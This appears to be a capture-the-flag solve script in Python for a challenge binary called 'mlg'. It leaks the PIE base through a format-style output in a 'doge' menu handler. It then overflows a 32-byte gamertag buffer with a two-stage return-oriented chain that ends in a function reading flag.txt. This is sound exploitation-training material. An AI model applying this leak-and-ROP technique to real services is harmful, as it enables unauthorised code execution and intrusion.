#!/usr/bin/env python3
"""Solve mlg: leak the PIE base through the doge handler, then ROP into the flag reader.

Usage:
  python3 solve_mlg.py local ./chall      # run a local copy (needs a flag.txt in its cwd)
  python3 solve_mlg.py remote HOST PORT
"""
import os
import re
import socket
import struct
import subprocess
import sys

# Offsets inside the binary (file-relative, as in the disassembly).
DOGE_FN = 0x1387          # printed by the doge leak, used to find the PIE base
MENU_RET = 0x168F         # main: bump the 0x4058 counter, then call the gate
RET_GADGET = 0x1386       # bare `ret`, realigns the stack before the win call
WIN = 0x158C              # reads flag.txt when the counter is greater than 1

BUF_TO_RET = 40           # 32-byte gamertag buffer + saved rbp


class Local:
    def __init__(self, path, cwd):
        self.p = subprocess.Popen([path], stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                                  stderr=subprocess.STDOUT, cwd=cwd)
        self.fd = self.p.stdout.fileno()

    def read_chunk(self):
        return os.read(self.fd, 4096)

    def send(self, data):
        self.p.stdin.write(data)
        self.p.stdin.flush()


class Remote:
    def __init__(self, host, port):
        self.s = socket.create_connection((host, port), timeout=5)

    def read_chunk(self):
        return self.s.recv(4096)

    def send(self, data):
        self.s.sendall(data)


class Session:
    def __init__(self, conn):
        self.conn = conn
        self.buf = b""

    def recv_until(self, delim):
        while delim not in self.buf:
            chunk = self.conn.read_chunk()
            if not chunk:
                raise EOFError(f"connection closed while waiting for {delim!r}")
            self.buf += chunk
        idx = self.buf.index(delim) + len(delim)
        out, self.buf = self.buf[:idx], self.buf[idx:]
        return out

    def recv_all(self):
        out = self.buf
        self.buf = b""
        while True:
            try:
                chunk = self.conn.read_chunk()
            except OSError:
                break
            if not chunk:
                break
            out += chunk
        return out

    def send(self, data):
        self.conn.send(data)


def menu_choice(s, choice):
    s.recv_until(b"otion:")
    s.send(f"{choice}\n".encode())


def leak_pie(s):
    menu_choice(s, 2)                      # doge
    s.recv_until(b"do u love doge?")
    s.send(b"no\n")
    s.recv_until(b"kil doge?")
    s.send(b"yes\n")
    s.recv_until(b"AAAAAAAAAAAAA")
    line = "AAAAAAAAAAAAA" + s.recv_until(b"\n").decode(errors="replace")
    m = re.search(r"AAAAAAAAAAAAA(0x[0-9a-fA-F]+)", line)
    if not m:
        raise RuntimeError(f"no leak in output: {line!r}")
    base = int(m.group(1), 16) - DOGE_FN
    if base & 0xFFF:
        raise RuntimeError(f"leaked base {base:#x} is not page aligned")
    return base


def overflow(s, target):
    menu_choice(s, 420)                    # gamertag entry, read(0, buf, 0x80)
    s.recv_until(b"gamertag: ")
    fake_rbp = struct.pack("<Q", 0x4141414141414141)
    payload = b"A" * (BUF_TO_RET - 8) + fake_rbp + b"".join(struct.pack("<Q", t) for t in target)
    s.send(payload)


def main():
    mode = sys.argv[1]
    if mode == "local":
        conn = Local(sys.argv[2], cwd=sys.argv[3])
    else:
        conn = Remote(sys.argv[2], int(sys.argv[3]))
    s = Session(conn)

    base = leak_pie(s)
    print(f"[+] PIE base: {base:#x}")

    # Stage 1: return into main so the counter goes from 1 to 2.
    overflow(s, [base + MENU_RET])
    s.recv_until(b"QUICKSCOPE???????")
    print("[+] counter raised to 2")

    # Stage 2: return through a ret gadget into the flag reader.
    overflow(s, [base + RET_GADGET, base + WIN])
    out = s.recv_all()
    print(out.decode(errors="replace"))


if __name__ == "__main__":
    main()
